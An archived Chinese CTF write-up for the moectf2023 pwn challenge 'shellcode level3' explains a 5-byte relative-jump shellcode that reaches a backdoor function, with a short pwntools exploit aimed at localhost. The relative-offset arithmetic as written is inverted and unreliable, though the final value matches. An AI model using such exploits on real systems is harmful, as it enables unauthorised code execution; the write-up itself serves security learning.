---
title: moectf2023 - shellcode level3
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/24/shellcode_level3
published_at: '2023-09-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:73141b66922996ee359d5fa4cc4d50c8b84adee34e1aacbb2fb37bb22b83ac6a
---

> **原文标题**：moectf2023 - shellcode level3
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/24/shellcode_level3>
> **发布日期**：2023-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`shellcode_level3`, NX on, PIE off, Canary off, RELRO partial
ghidra分析为64位程序

## 解题思路

程序读入5字节并执行，且存在后门函数
考虑跳转指令执行shellcode跳转到此处

Shellcode: e8 -> call; e9 -> jmp
后面可跟相对地址（跳转地址-跳转命令所在地址+5）
相对地址为4Bytes

全局变量code地址0x404089，后门函数`givemeshell`地址0x4011d6
那么相对地址为0x404089 + 5 - 0x4011d6 = 0xffffd148 `int32_t`

## EXPLOIT

```iseeu
from pwn import *
sh = remote('localhost', 46239)
sh.sendline(b'\xe9' + p32(0xffffd148))
sh.interactive()
```

Done.
